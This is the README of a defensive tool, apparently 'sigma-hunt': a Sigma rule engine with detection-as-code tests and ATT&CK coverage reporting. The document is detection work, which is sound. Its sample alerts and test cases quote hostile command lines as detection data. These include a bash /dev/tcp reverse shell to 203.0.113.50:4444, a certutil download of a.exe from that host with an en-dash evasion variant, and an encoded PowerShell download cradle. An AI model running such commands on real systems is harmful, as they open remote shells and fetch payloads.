# sigma-hunt

A from-scratch [Sigma](https://github.com/SigmaHQ/sigma) detection-rule
engine with a **detection-as-code test harness** and **MITRE ATT&CK coverage
reporting**. It loads standard Sigma YAML rules, compiles them into
predicates, and runs them directly over JSON / JSONL event logs (Sysmon,
Windows System/Security, Linux process telemetry, or ECS-normalized data).
No SIEM required.

It ships with a 9-rule pack, 43 labelled test cases, and a simulated
intrusion log for a walkthrough: macro document → encoded PowerShell → certutil
download → scheduled-task persistence → AD discovery → LSASS access → lateral
service install → outbound RDP, plus a Linux web-shell reverse shell. Every
rule fires on that chain, and none fire on the benign look-alike events
mixed in with it.

## Why this exists

The other blue-team tools in this repo detect threats with hand-written
Python (`log-triage-assistant`, `process_threat_hunter`). Real SOCs don't
work that way. Detections are written as **portable, vendor-neutral rules**,
reviewed like code, and covered by tests in CI. `sigma-hunt` shows that
workflow end to end:

1. **Engine.** It implements the Sigma spec itself (condition grammar, value
   modifiers, wildcard semantics) instead of wrapping pySigma, so the matching
   logic is visible and tested.
2. **Detection-as-code.** Every rule has `should_match` cases (to catch false
   negatives and evasion variants) and `should_not_match` cases (to pin known
   false positives). `sigmahunt test` fails CI if a rule edit breaks either.
3. **Coverage.** `sigmahunt coverage` maps the rule pack onto the ATT&CK
   tactics, so the gaps are visible.

## Quick start

```bash
cd sigma-hunt
pip install -e ".[dev]"

# Hunt through the sample intrusion log
sigmahunt scan -r rules -e samples/events.jsonl

# Only high+ rules; exit 1 if anything critical fires (CI / cron gate)
sigmahunt scan -r rules -e samples/events.jsonl --min-level high --fail-on critical

# Full JSON report (summary + every alert with its source event)
sigmahunt scan -r rules -e samples/events.jsonl --json -o alerts.json

# Run the detection unit tests; fail if any rule has no tests
sigmahunt test -r rules -t rule_tests --require-tests

# Lint/compile rules, and show ATT&CK coverage
sigmahunt validate -r rules
sigmahunt coverage -r rules

# Run the same Sysmon-named rules over ECS-normalized events (Elastic Agent / Winlogbeat)
sigmahunt scan -r rules -e my_ecs_events.jsonl --field-map mappings/ecs.yml
```

Sample output:

```
sigma-hunt: 9 rules x 18 events -> 11 alert(s)

[CRIT] event #13  Suspicious LSASS Process Access  (T1003.001)
        WS-FIN-042: C:\Users\Public\svc.exe -> C:\Windows\system32\lsass.exe (access 0x1010)
[CRIT] event #17  Linux Reverse Shell Command Line  (T1059.004,T1095)
        web-prod-03: bash -c 'bash -i >& /dev/tcp/203.0.113.50/4444 0>&1'
[HIGH] event #7   PowerShell Encoded Command With Download Cradle  (T1059.001,T1027)
        WS-FIN-042: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...
...
```

Exit codes: `0` OK, `1` alerts at/above `--fail-on` or failing rule tests,
`2` invalid rule / event file / arguments.

## Supported Sigma features

| Area | Supported |
|---|---|
| Search identifiers | field maps (AND), lists of maps (OR), keyword lists (match any field value, including nested) |
| Values | case-insensitive by default, `*` / `?` wildcards with `\` escapes, `null`, numbers (int/str agnostic), value lists (OR) |
| Match modifiers | `contains`, `startswith`, `endswith`, `re` (+ `i`/`m`/`s` flags), `cidr` (IPv4/IPv6), `exists`, `gt`/`gte`/`lt`/`lte` |
| Transform modifiers | `base64`, `base64offset`, `wide`/`utf16le`, `utf16be`, `windash` (`-`, `/`, en/em dash, horizontal bar) |
| Flags | `all`, `cased` |
| Conditions | `and` / `or` / `not`, parentheses, `1 of X*`, `all of X*`, `1 of them` / `all of them` (excludes `_`-prefixed helpers), condition lists |
| Logsource | Rules are gated by `product`/`category`/`service`. Logsource comes from an explicit `logsource` object on the event, or is inferred from Sysmon `Channel` + `EventID` and Windows `System`/`Security` channels |
| Field mapping | YAML `field_mappings` (Sigma name → dotted event path), with fallback to the original name |

Rules are validated at load time. Unknown or conflicting modifiers, undefined
identifiers in the condition, `1 of x*` patterns that match nothing, invalid
regexes/CIDRs, bad levels and duplicate rule IDs are all rejected with the
source file named. Deprecated aggregation pipes (`| count() by …`) are
rejected with an explanation instead of being silently ignored.

### Example: matching an encoded payload without decoding it

```yaml
selection_payload:
  CommandLine|wide|base64offset|contains:
    - 'DownloadString'
    - 'IEX'
```

PowerShell's `-EncodedCommand` is base64 of UTF-16LE text, and the substring's
encoded form depends on its byte alignment within the blob. `wide` re-encodes
the needle as UTF-16LE, and `base64offset` generates the three
alignment-stable base64 fragments. The rule matches the payload whatever
precedes it, with no decoding step. The test suite checks every alignment.

## Detection-as-code tests

```yaml
# rule_tests/certutil_download.yml
rule_id: f8ebcf24-49c2-443c-9868-d71efd82c451
should_match:
  - name: unicode en-dash evasion
    event:
      Image: 'C:\Windows\System32\certutil.exe'
      CommandLine: "certutil \u2013urlcache \u2013f http://203.0.113.50/a.exe a.exe"
should_not_match:
  - name: urlcache without a URL (cache inspection)
    event:
      Image: 'C:\Windows\System32\certutil.exe'
      CommandLine: 'certutil -urlcache *'
```

The harness uses the same logsource gating as `scan`, so a test can also
check that a rule does **not** fire on the wrong telemetry type. Failures are
labelled as *false negative* or *false positive*.

## Bundled rule pack

| Rule | Level | ATT&CK |
|---|---|---|
| PowerShell Encoded Command With Download Cradle | high | T1059.001, T1027 |
| Certutil Used To Download Or Decode Payload | high | T1105, T1140 |
| Suspicious LSASS Process Access | critical | T1003.001 |
| Office Application Spawns Script Interpreter | high | T1566.001, T1204.002 |
| Scheduled Task Created From Suspicious Location Or Trigger | medium | T1053.005 |
| Suspicious Service Installed (7045) | high | T1543.003, T1569.002 |
| Linux Reverse Shell Command Line | critical | T1059.004, T1095 |
| Active Directory Privileged Group And Trust Discovery | medium | T1069.002, T1482 |
| Outbound RDP Connection To Public Address | medium | T1021.001, T1048 |

16 techniques across 10 of 14 ATT&CK tactics. Run `sigmahunt coverage` to
see the matrix and the uncovered tactics.

## Project layout

```
sigma-hunt/
├── sigmahunt/
│   ├── modifiers.py   # value semantics + every field modifier -> predicate
│   ├── condition.py   # condition tokenizer, recursive-descent parser, evaluator
│   ├── rule.py        # YAML loading, validation, rule compilation
│   ├── engine.py      # logsource inference, field mapping, scanning, summaries
│   ├── harness.py     # detection-as-code test runner
│   ├── coverage.py    # ATT&CK tactic/technique coverage
│   ├── cli.py         # scan / test / validate / coverage
│   └── data/attack_techniques.json  # technique -> name + tactics (ATT&CK subset)
├── rules/             # 9 Sigma rules
├── rule_tests/        # 43 labelled positive/negative cases
├── samples/events.jsonl   # simulated intrusion + benign noise
├── mappings/ecs.yml   # Sysmon field names -> Elastic Common Schema
└── tests/             # 117 pytest tests
```

## Design notes

- **Compile once, match many.** Each rule is compiled to closures with
  precompiled regexes at load time. Conditions are parsed into an AST and
  evaluated with short-circuiting, so per-event cost is mostly field lookups.
- **Tactic placement is data-driven.** Sigma tags don't say which tactic a
  technique belongs to, so a naive cross-product would claim, for example,
  that T1105 is a defense-evasion technique. Coverage uses a bundled
  technique→tactic table and only falls back to the rule's own tags for
  techniques it doesn't know.
- **Only one dependency.** The engine needs PyYAML and nothing else.

## Running the tests

```bash
pip install -e ".[dev]"
pytest -q                                              # engine unit tests
sigmahunt test -r rules -t rule_tests --require-tests  # rule tests
```

To gate a repo in CI, run both commands in a GitHub Actions job. Each exits
non-zero on failure.

## Possible extensions

- Sigma **correlation rules** (`event_count`, `value_count`, `temporal`) over
  sliding time windows, e.g. "5 failed logons then a success within 10 minutes".
- A `convert` backend that emits Splunk SPL / KQL from the same AST.
- An LLM-assisted "draft a rule from this incident" command that is only
  accepted once the generated rule passes the harness on analyst-supplied
  positive and negative samples.
